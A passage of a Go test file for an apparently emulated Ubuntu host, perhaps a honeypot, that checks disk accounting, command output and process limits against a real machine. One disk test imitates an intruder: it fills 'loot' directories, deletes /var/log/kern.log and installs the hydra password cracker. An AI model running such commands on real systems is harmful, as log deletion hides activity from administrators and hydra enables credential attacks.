	b.has("nproc; lscpu", strconv.Itoa(b.d.Machine.CPUs)+"\n", b.d.Machine.CPUModel)
	b.has("dmidecode -s system-product-name", "B200")
	b.has("lspci -nn | grep 3D", b.d.Machine.GPUPCI)
}

// TestDiskUseFollowsTheAttacker writes and removes files of known size and looks at every tool that adds them up.
func TestDiskUseFollowsTheAttacker(t *testing.T) {
	b := newSeat(t)
	used := func(mount string) (used, avail, inodes int) {
		f := strings.Fields(b.run("df --output=used,avail,iused " + mount + " | tail -1; df -i " + mount + " | tail -1"))
		if len(f) < 6 {
			t.Fatalf("%q", f)
		}
		f = strings.Fields(b.run("df " + mount + " | tail -1; df -i " + mount + " | tail -1"))
		used, _ = strconv.Atoi(f[2])
		avail, _ = strconv.Atoi(f[3])
		inodes, _ = strconv.Atoi(f[8])
		return used, avail, inodes
	}
	for _, x := range []struct{ mount, dir string }{{"/", "/root/loot"}, {"/dev/shm", "/dev/shm/loot"}, {"/raid", "/raid/loot"}} {
		u0, a0, i0 := used(x.mount)
		b.run("mkdir -p " + x.dir + " && dd if=/dev/zero of=" + x.dir + "/a bs=1M count=3 && dd if=/dev/urandom of=" + x.dir + "/b bs=1M count=2 && fallocate -l 3G " + x.dir + "/c")
		u1, a1, i1 := used(x.mount)
		if d := u1 - u0; d < 3<<20+5120 || d > 3<<20+5120+64 || a0-a1 != d || i1-i0 != 4 {
			t.Errorf("%s: %d KiB more, %d less free, %d more inodes", x.mount, d, a0-a1, i1-i0)
		}
		if s := strings.Fields(b.run("du -sk " + x.dir)); len(s) != 2 || s[0] != "3150852" && s[0] != "3150848" {
			t.Errorf("du %q", s)
		}
		b.has("du -h "+x.dir+"/a "+x.dir+"/c", "3.0M\t", "3.0G\t")
		b.run("rm -rf " + x.dir)
		if u, a, i := used(x.mount); u != u0 || a != a0 || i != i0 {
			t.Errorf("%s: after removing it %d %d %d, was %d %d %d", x.mount, u, a, i, u0, a0, i0)
		}
	}
	u0, _, _ := used("/")
	b.has("cd /tmp; fallocate a; fallocate -l 0 a; fallocate -l 1M /nope/a; fallocate -l 1M a b; fallocate -l 1MiB a; fallocate -o 1M -l 1M a; ls -ls a", "fallocate: no length argument specified\nfallocate: invalid length value specified\nfallocate: cannot open /nope/a: No such file or directory\nfallocate: unexpected number of arguments\n2048 -rw-r--r-- 1 root root 2097152 ")
	b.run("rm -f /swap.img /var/log/kern.log /usr/share/dict/words; apt-get install -y hydra")
	if u1, _, _ := used("/"); u1 == u0 {
		t.Error("nothing changed")
	}
}

// TestPlainPrograms asks for what every Ubuntu has. The answers are those of a real one.
func TestPlainPrograms(t *testing.T) {
	b := newSeat(t)
	for line, want := range map[string]string{
		"taskset -c 0 echo hi; taskset zz echo a; taskset -c 0 nosuch; echo $?": "hi\ntaskset: failed to parse CPU mask: zz\ntaskset: failed to execute nosuch: No such file or directory\n127\n",
		"taskset": "taskset: bad usage\nTry 'taskset --help' for more information.\n",
		"flock /tmp/l echo a; flock -n /tmp/l -c 'echo b'; exec 9>/tmp/x; flock -n 9; echo $?; flock; echo $?; ls /tmp/l": "a\nb\n0\nflock: not enough arguments\nTry 'flock --help' for more information.\n64\n/tmp/l\n",
		"mountpoint /; mountpoint /etc; echo $?; mountpoint -q /; echo $?; mountpoint /nope":                              "/ is a mountpoint\n/etc is not a mountpoint\n32\n0\nmountpoint: /nope: No such file or directory\n",
		"mkdir /tmp/ff; cd /tmp/ff; mkfifo a b; stat -c '%A %n' a b; mkfifo a; echo $?; mkfifo -m 600 c; stat -c %A c":    "prw-r--r-- a\nprw-r--r-- b\nmkfifo: cannot create fifo 'a': File exists\n1\nprw-------\n",
		"cd /tmp; mknod d c 1 3; stat -c %A d; mknod x c 1; mknod d p":                                                    "crw-r--r--\nmknod: missing operand after ‘1’\nTry 'mknod --help' for more information.\nmknod: d: File exists\n",
		"cd /tmp; link a; link /nope q":                                                                 "link: missing operand after 'a'\nTry 'link --help' for more information.\nlink: cannot create link 'q' to '/nope': No such file or directory\n",
		"getopt -o ab: --long foo,bar: -- -a -b x --bar y z":                                            " -a -b 'x' --bar 'y' -- 'z'\n",
		"getopt -o a -- -z; echo $?":                                                                    "getopt: invalid option -- 'z'\n --\n1\n",
		"echo hé | iconv -f utf8 -t latin1 | od -An -tx1":                                               " 68 e9 0a\n",
		"echo hé | iconv -f utf8 -t ascii; echo $?":                                                     "hiconv: illegal input sequence at position 1\n1\n",
		"echo ab | iconv -t utf-16le | base64":                                                          "YQBiAAoA\n",
		"apt-mark hold bash; apt-mark showhold; apt-mark unhold bash; apt-mark hold nosuchpkg; echo $?": "bash set on hold.\nbash\nCanceled hold on bash.\nE: Unable to locate package nosuchpkg\nE: No packages found\n100\n",
		"echo ant > /tmp/a.txt; gzip -k /tmp/a.txt; zgrep an /tmp/a.txt.gz; zcmp /tmp/a.txt.gz /tmp/a.txt; echo $?; zgrep zz /tmp/a.txt.gz; echo $?": "ant\n0\n1\n",
		"setarch x86_64 uname -m; linux64 uname -s; unshare -r id -u; setpriv --reuid nobody id -un; runuser -u nobody -- id -un":                    "x86_64\nLinux\n0\nnobody\nnobody\n",
		"nologin; echo $?; hostid; which.debianutils ls":              "This account is currently not available.\n1\n007f0101\n/usr/bin/ls\n",
		"run-parts --list /etc/cron.daily | head -1; run-parts /nope": "/etc/cron.daily/apport\nrun-parts: failed to open directory /nope: No such file or directory\n",
		"start-stop-daemon --start -b -m -p /tmp/p --exec /usr/bin/sleep -- 100; start-stop-daemon --status -p /tmp/p; echo $?; pgrep -x sleep | diff - /tmp/p; start-stop-daemon --stop -p /tmp/p; echo $?; pgrep -x sleep": "0\n0\n",
		"renice -n 5 -p 999999; ldd /etc/passwd; pwdx 1": "renice: failed to get priority for 999999 (process ID): No such process\n\tnot a dynamic executable\n1: /\n",
	} {
		if got := b.run(line); got != want {
			t.Errorf("%s:\n%q, want\n%q", line, got, want)
		}
	}
	b.has("ldd /bin/ls", "\tlinux-vdso.so.1 (0x00007ffc", "\tlibselinux.so.1 => /lib/x86_64-linux-gnu/libselinux.so.1 (0x00007f", "\t/lib64/ld-linux-x86-64.so.2 (0x00007f")
	b.has("locale; pmap 1 | tail -1; prlimit -n; lslogins", "LANG=en_US.UTF-8\n", "LC_CTYPE=\"en_US.UTF-8\"\n", " total ", "NOFILE   max number of open files", "    0 root")
	// Every program that Ubuntu's base packages bring is there and says something of itself.
	for l := range strings.Lines(plain) {
		for _, n := range strings.Fields(strings.Split(l, "|")[0]) {
			if b.status("command -v "+n) != 0 {
				t.Errorf("no %s", n)
			}
			b.run(n + " --version </dev/null; " + n + " --help </dev/null; " + n + " </dev/null; " + n + " /nope </dev/null")
		}
	}
}

// How many processes a user may have follows from the memory, and three places say it.
func TestTaskLimitsAgree(t *testing.T) {
	b := newSeat(t)
	s := strings.Fields(b.run("ulimit -u; ulimit -i; getconf CHILD_MAX; awk '/Max processes/{print $3}' /proc/self/limits"))
	if len(s) != 4 || s[0] != s[1] || s[0] != s[2] || s[0] != s[3] {
		t.Errorf("the limits are %v", s)
	}
}
